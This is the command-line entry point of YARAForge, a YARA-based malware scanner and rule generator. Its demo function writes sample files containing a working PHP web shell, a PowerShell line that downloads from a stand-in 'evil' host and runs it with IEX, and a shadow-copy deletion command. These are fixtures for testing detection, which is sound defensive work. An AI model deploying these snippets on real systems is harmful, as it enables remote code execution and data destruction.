"""
main.py — YARAForge CLI entry point.

Provides commands:
  scan      — Scan files/directories against YARA rules
  generate  — Generate a YARA rule from a suspicious file sample
  validate  — Validate YARA rule files for correctness and quality
  list      — List all loaded rules with metadata
  report    — Generate a full scan report (HTML + JSON)
  demo      — Run a demonstration with sample files

Usage:
    python -m yaraforge <command> [options]
"""

import argparse
import json
import os
import sys
import time
from typing import List, Optional

from .scanner import Scanner, ScanConfig
from .rule_generator import RuleGenerator
from .rule_validator import RuleValidator, Severity
from .report_generator import ReportGenerator
from .utils import format_file_size


# ANSI color codes for terminal output
class Colors:
    RESET = "\033[0m"
    BOLD = "\033[1m"
    RED = "\033[91m"
    YELLOW = "\033[93m"
    GREEN = "\033[92m"
    BLUE = "\033[94m"
    CYAN = "\033[96m"
    MAGENTA = "\033[95m"
    DIM = "\033[2m"
    UNDERLINE = "\033[4m"


def colored(text: str, color: str) -> str:
    """Apply ANSI color if stdout is a TTY."""
    if sys.stdout.isatty():
        return f"{color}{text}{Colors.RESET}"
    return text


def severity_color(severity: str) -> str:
    """Map severity to ANSI color."""
    return {
        "critical": Colors.RED,
        "high": Colors.RED,
        "medium": Colors.YELLOW,
        "low": Colors.GREEN,
        "info": Colors.BLUE,
        "unknown": Colors.DIM,
    }.get(severity.lower(), Colors.RESET)


BANNER = r"""
 __  __ ___    ___   ___    ___ ___ ___ ___  ___ 
 \ \/ //_\ \  / _ \ /_\ \  / __/ __| __/ __|/ ____|
  >  < / _ \/| | | |/ _ \/| (__\__ \__| (__|  ___/
 /_/\_/_/ \_/|_| |_/_/ \_/ \___|___/___/\___|_____|

  YARAForge v1.0.0 — Custom YARA Rule Engine & Malware Scanner
  Author: Edward Marez | github.com/marez8505/YARAForge
"""

# Default rules directory (relative to this package)
DEFAULT_RULES_DIR = os.path.join(os.path.dirname(__file__), "rules")


def print_banner():
    print(colored(BANNER, Colors.CYAN))


# ---------------------------------------------------------------------------
# Command: scan
# ---------------------------------------------------------------------------

def cmd_scan(args):
    """Scan a file or directory against YARA rules."""
    print_banner()

    config = ScanConfig(
        recursive=args.recursive,
        max_file_size=args.max_size * 1024 * 1024,
    )
    scanner = Scanner(config)

    rules_path = args.rules or DEFAULT_RULES_DIR
    if not os.path.exists(rules_path):
        print(colored(f"[!] Rules path not found: {rules_path}", Colors.RED))
        sys.exit(1)

    print(f"[*] Loading rules from: {colored(rules_path, Colors.CYAN)}")
    n_rules = scanner.load_rules(rules_path, recursive=True)
    print(f"[+] Loaded {colored(str(n_rules), Colors.GREEN)} rules")

    if not os.path.exists(args.target):
        print(colored(f"[!] Target not found: {args.target}", Colors.RED))
        sys.exit(1)

    print(f"[*] Scanning: {colored(args.target, Colors.CYAN)}")
    print("-" * 60)

    # Progress callback
    last_print = [time.time()]

    def on_progress(progress):
        now = time.time()
        if now - last_print[0] >= 0.5:  # throttle to 2Hz
            print(
                f"\r[*] Scanned {progress.files_scanned} files "
                f"({progress.matches_found} matches) "
                f"@ {progress.files_per_second():.0f} files/s",
                end="",
                flush=True,
            )
            last_print[0] = now

    result = scanner.scan(
        args.target,
        recursive=args.recursive,
        progress_callback=on_progress,
    )
    print()  # newline after progress

    # Print results
    print("-" * 60)
    print(colored(f"[+] Scan complete in {result.scan_time_seconds:.2f}s", Colors.GREEN))
    print(f"    Files scanned:  {result.files_scanned}")
    print(f"    Files skipped:  {result.files_skipped}")
    print(f"    Matches found:  {colored(str(result.total_matches), Colors.RED if result.total_matches else Colors.GREEN)}")
    print()

    if result.matches:
        print(colored("  MATCHES:", Colors.BOLD))
        print("-" * 60)

        # Sort by severity
        sev_order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "unknown": 4}
        sorted_matches = sorted(result.matches, key=lambda m: sev_order.get(m.severity, 5))

        for match in sorted_matches:
            sev = match.severity.upper()
            sev_str = colored(f"[{sev:8}]", severity_color(match.severity))
            fname = os.path.basename(match.file_path)
            print(f"  {sev_str} {colored(match.rule_name, Colors.CYAN)}")
            print(f"          File: {fname} ({format_file_size(match.file_size)})")
            print(f"          Desc: {match.description}")
            if match.mitre_attack:
                print(f"          MITRE: {colored(match.mitre_attack, Colors.DIM)}")
            if match.string_matches and not args.quiet:
                print(f"          Matched strings:")
                for sm in match.string_matches[:5]:
                    print(f"            {sm.string_name} @ 0x{sm.offset:08X}: {sm.matched_preview[:60]!r}")
            print()

    else:
        print(colored("  [+] No matches found — target appears clean.", Colors.GREEN))

    # Write reports if requested
    if args.output:
        os.makedirs(args.output, exist_ok=True)
        reporter = ReportGenerator()
        json_path = os.path.join(args.output, "scan_report.json")
        html_path = os.path.join(args.output, "scan_report.html")
        reporter.generate_json(result, json_path)
        reporter.generate_html(result, html_path)
        print(f"\n[+] Reports written to: {args.output}/")


# ---------------------------------------------------------------------------
# Command: generate
# ---------------------------------------------------------------------------

def cmd_generate(args):
    """Generate a YARA rule from a suspicious file sample."""
    print_banner()

    if not os.path.isfile(args.sample):
        print(colored(f"[!] Sample file not found: {args.sample}", Colors.RED))
        sys.exit(1)

    print(f"[*] Analyzing sample: {colored(args.sample, Colors.CYAN)}")

    generator = RuleGenerator()
    rule = generator.generate_from_file(
        filepath=args.sample,
        rule_name=args.name,
        author=args.author,
        output_path=args.output,
    )

    if not args.output:
        print("\n" + colored("Generated Rule:", Colors.CYAN))
        print("-" * 60)
        print(rule)

    print(colored("\n[+] Rule generation complete.", Colors.GREEN))
    if args.output:
        print(f"[+] Written to: {args.output}")


# ---------------------------------------------------------------------------
# Command: validate
# ---------------------------------------------------------------------------

def cmd_validate(args):
    """Validate YARA rule files for syntax and quality."""
    print_banner()

    rules_path = args.rules or DEFAULT_RULES_DIR
    if not os.path.exists(rules_path):
        print(colored(f"[!] Path not found: {rules_path}", Colors.RED))
        sys.exit(1)

    print(f"[*] Validating rules in: {colored(rules_path, Colors.CYAN)}")

    validator = RuleValidator()

    # Collect rule files
    rule_files = []
    if os.path.isfile(rules_path):
        rule_files = [rules_path]
    else:
        for dirpath, _, files in os.walk(rules_path):
            for f in files:
                if f.endswith((".yar", ".yara", ".rules")):
                    rule_files.append(os.path.join(dirpath, f))

    from .rule_validator import ValidationResult
    combined = ValidationResult()

    for rule_file in sorted(rule_files):
        result = validator.validate_file(rule_file)
        combined.rules_parsed += result.rules_parsed
        combined.rules_valid += result.rules_valid
        combined.rules_with_errors += result.rules_with_errors
        combined.rules_with_warnings += result.rules_with_warnings
        combined.findings.extend(result.findings)

        rel_path = os.path.relpath(rule_file, rules_path if os.path.isdir(rules_path) else os.path.dirname(rules_path))
        status = (
            colored("OK", Colors.GREEN) if result.rules_with_errors == 0
            else colored("ERRORS", Colors.RED)
        )
        print(f"  {status:12} {rel_path} ({result.rules_parsed} rules)")

    print("\n" + combined.summary())
    print()

    # Print findings
    errors = combined.errors
    warnings = combined.warnings
    infos = combined.infos

    if errors:
        print(colored("ERRORS:", Colors.RED))
        for f in errors:
            print(f"  {f}")
        print()

    if warnings and not args.errors_only:
        print(colored("WARNINGS:", Colors.YELLOW))
        for f in warnings:
            print(f"  {f}")
        print()

    if infos and args.verbose:
        print(colored("INFO:", Colors.BLUE))
        for f in infos:
            print(f"  {f}")
        print()

    if combined.is_clean():
        print(colored("[+] All rules passed validation!", Colors.GREEN))
        sys.exit(0)
    else:
        print(colored(f"[!] Validation found {len(errors)} error(s).", Colors.RED))
        sys.exit(1)


# ---------------------------------------------------------------------------
# Command: list
# ---------------------------------------------------------------------------

def cmd_list(args):
    """List all loaded rules with their metadata."""
    print_banner()

    rules_path = args.rules or DEFAULT_RULES_DIR
    if not os.path.exists(rules_path):
        print(colored(f"[!] Rules path not found: {rules_path}", Colors.RED))
        sys.exit(1)

    scanner = Scanner()
    scanner.load_rules(rules_path, recursive=True)
    rules = scanner.list_rules()

    if args.format == "json":
        print(json.dumps(rules, indent=2))
        return

    # Table format
    print(f"{'RULE NAME':<45} {'SEVERITY':<10} {'TAGS':<30} {'STRINGS':>7}")
    print("-" * 100)

    for rule in sorted(rules, key=lambda r: (r["severity"], r["name"])):
        tags = ", ".join(rule["tags"])[:28]
        sev = rule["severity"]
        sev_str = colored(f"{sev:<10}", severity_color(sev))
        print(f"{rule['name']:<45} {sev_str} {tags:<30} {rule['strings_count']:>7}")

    print(f"\n[+] Total: {len(rules)} rules loaded from {rules_path}")


# ---------------------------------------------------------------------------
# Command: report
# ---------------------------------------------------------------------------

def cmd_report(args):
    """Generate full scan reports (HTML + JSON)."""
    print_banner()

    config = ScanConfig(
        recursive=args.recursive,
        max_file_size=50 * 1024 * 1024,
    )
    scanner = Scanner(config)

    rules_path = args.rules or DEFAULT_RULES_DIR
    print(f"[*] Loading rules from: {rules_path}")
    n_rules = scanner.load_rules(rules_path, recursive=True)
    print(f"[+] Loaded {n_rules} rules")

    print(f"[*] Scanning: {args.target}")
    result = scanner.scan(args.target, recursive=args.recursive)

    output_dir = args.output or "./yaraforge_report"
    os.makedirs(output_dir, exist_ok=True)

    reporter = ReportGenerator()
    html_path = os.path.join(output_dir, "scan_report.html")
    json_path = os.path.join(output_dir, "scan_report.json")

    reporter.generate_html(result, html_path)
    reporter.generate_json(result, json_path)

    print(f"\n[+] Report generated:")
    print(f"    HTML: {html_path}")
    print(f"    JSON: {json_path}")
    print(f"\n{result.summary()}")


# ---------------------------------------------------------------------------
# Command: demo
# ---------------------------------------------------------------------------

def cmd_demo(args):
    """Run a demonstration with auto-generated sample files."""
    print_banner()
    print(colored("[*] YARAForge Demo Mode", Colors.CYAN))
    print("=" * 60)

    # Try to generate sample files first
    sample_dir = os.path.join(os.path.dirname(os.path.dirname(__file__)), "sample_files")
    samples_script = os.path.join(sample_dir, "generate_samples.py")

    sample_output = os.path.join(sample_dir, "generated")

    if not os.path.exists(sample_output):
        print(f"[*] Generating sample files in {sample_output}...")
        import subprocess
        result = subprocess.run(
            [sys.executable, samples_script, "--output", sample_output],
            capture_output=True, text=True
        )
        if result.returncode != 0:
            print(f"[!] Could not generate samples: {result.stderr[:200]}")
            # Create minimal inline samples for demo
            sample_output = _create_inline_demo_samples()
    else:
        print(f"[*] Using existing samples from {sample_output}")

    # Run scan
    print(f"\n[*] Scanning demo samples...")
    print("-" * 60)

    config = ScanConfig(recursive=True)
    scanner = Scanner(config)
    n = scanner.load_rules(DEFAULT_RULES_DIR, recursive=True)
    print(f"[+] Loaded {n} rules")

    result = scanner.scan(sample_output, recursive=True)

    print(f"\n[+] Demo scan complete!")
    print(f"    Files scanned: {result.files_scanned}")
    print(f"    Matches found: {colored(str(result.total_matches), Colors.RED if result.total_matches else Colors.GREEN)}")
    print()

    if result.matches:
        sev_order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "unknown": 4}
        sorted_matches = sorted(result.matches, key=lambda m: sev_order.get(m.severity, 5))

        for match in sorted_matches:
            sev_str = colored(f"[{match.severity.upper():8}]", severity_color(match.severity))
            fname = os.path.basename(match.file_path)
            print(f"  {sev_str} {colored(match.rule_name, Colors.CYAN)}")
            print(f"          File: {fname}")
            if match.string_matches:
                sm = match.string_matches[0]
                print(f"          Match: {sm.string_name} @ 0x{sm.offset:08X}")
            print()

    # Generate demo report
    demo_report_dir = os.path.join(sample_output, "report")
    os.makedirs(demo_report_dir, exist_ok=True)
    reporter = ReportGenerator()
    html_path = os.path.join(demo_report_dir, "demo_report.html")
    json_path = os.path.join(demo_report_dir, "demo_report.json")
    reporter.generate_html(result, html_path)
    reporter.generate_json(result, json_path)

    print(f"[+] Demo report saved to: {demo_report_dir}/")
    print(colored("\n[+] Demo complete!", Colors.GREEN))


def _create_inline_demo_samples() -> str:
    """Create minimal demo sample files in a temp directory."""
    import tempfile
    demo_dir = os.path.join(tempfile.gettempdir(), "yaraforge_demo")
    os.makedirs(demo_dir, exist_ok=True)

    # Fake ransomware note
    with open(os.path.join(demo_dir, "README_TO_DECRYPT.txt"), "w") as f:
        f.write("YOUR_FILES_ARE_ENCRYPTED\nHOW_TO_RECOVER your files...\n"
                "CryptEncrypt CryptGenKey CryptAcquireContext\n"
                "vssadmin delete shadows /all\n")

    # Fake webshell
    with open(os.path.join(demo_dir, "shell.php"), "w") as f:
        f.write("<?php\n@eval($_POST['cmd']);\n"
                "system($_GET['exec']);\n"
                "passthru($_REQUEST['run']);\n?>")

    # Fake PowerShell dropper
    with open(os.path.join(demo_dir, "dropper.ps1"), "w") as f:
        f.write("powershell -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand "
                "SQBFAFgAIAA=\n"
                "$c = New-Object Net.WebClient\n"
                "$c.DownloadString('http://evil.dyndns.org/payload')|IEX\n")

    # Clean file
    with open(os.path.join(demo_dir, "clean.txt"), "w") as f:
        f.write("This is a normal text file with no malicious content.\n"
                "Created for YARAForge demonstration.\n")

    return demo_dir


# ---------------------------------------------------------------------------
# Argument parser
# ---------------------------------------------------------------------------

def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="yaraforge",
        description="YARAForge — Custom YARA Rule Collection and File Scanner",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python -m yaraforge scan --target ./suspicious.exe --rules ./yaraforge/rules/
  python -m yaraforge scan --target ./evidence/ --recursive --output ./reports/
  python -m yaraforge generate --sample ./malware.bin --output ./new_rule.yar
  python -m yaraforge validate --rules ./yaraforge/rules/
  python -m yaraforge list --rules ./yaraforge/rules/ --format table
  python -m yaraforge demo
""",
    )

    parser.add_argument("--version", action="version", version="YARAForge 1.0.0")

    subparsers = parser.add_subparsers(dest="command", metavar="command")
    subparsers.required = True

    # --- scan ---
    scan_p = subparsers.add_parser("scan", help="Scan files/directories against YARA rules")
    scan_p.add_argument("--target", "-t", required=True, help="File or directory to scan")
    scan_p.add_argument("--rules", "-r", default=None, help="Rules file or directory (default: built-in)")
    scan_p.add_argument("--recursive", "-R", action="store_true", help="Recursively scan directories")
    scan_p.add_argument("--output", "-o", default=None, help="Output directory for reports")
    scan_p.add_argument("--max-size", type=int, default=50, metavar="MB", help="Max file size in MB (default: 50)")
    scan_p.add_argument("--quiet", "-q", action="store_true", help="Suppress matched string details")
    scan_p.set_defaults(func=cmd_scan)

    # --- generate ---
    gen_p = subparsers.add_parser("generate", help="Generate a YARA rule from a sample file")
    gen_p.add_argument("--sample", "-s", required=True, help="Sample file to analyze")
    gen_p.add_argument("--output", "-o", default=None, help="Output .yar file path")
    gen_p.add_argument("--name", "-n", default=None, help="Rule name (auto-derived if not set)")
    gen_p.add_argument("--author", "-a", default="Edward Marez", help="Author name")
    gen_p.set_defaults(func=cmd_generate)

    # --- validate ---
    val_p = subparsers.add_parser("validate", help="Validate YARA rule files")
    val_p.add_argument("--rules", "-r", default=None, help="Rules file or directory")
    val_p.add_argument("--errors-only", action="store_true", help="Show only errors, not warnings")
    val_p.add_argument("--verbose", "-v", action="store_true", help="Show info-level findings")
    val_p.set_defaults(func=cmd_validate)

    # --- list ---
    list_p = subparsers.add_parser("list", help="List all rules with metadata")
    list_p.add_argument("--rules", "-r", default=None, help="Rules file or directory")
    list_p.add_argument("--format", choices=["table", "json"], default="table")
    list_p.set_defaults(func=cmd_list)

    # --- report ---
    rep_p = subparsers.add_parser("report", help="Generate HTML + JSON scan report")
    rep_p.add_argument("--target", "-t", required=True, help="File or directory to scan")
    rep_p.add_argument("--rules", "-r", default=None, help="Rules directory")
    rep_p.add_argument("--output", "-o", default="./yaraforge_report", help="Output directory")
    rep_p.add_argument("--recursive", "-R", action="store_true", help="Recursive scan")
    rep_p.set_defaults(func=cmd_report)

    # --- demo ---
    demo_p = subparsers.add_parser("demo", help="Run a demonstration with sample files")
    demo_p.set_defaults(func=cmd_demo)

    return parser


def main():
    """Main entry point."""
    parser = build_parser()
    args = parser.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
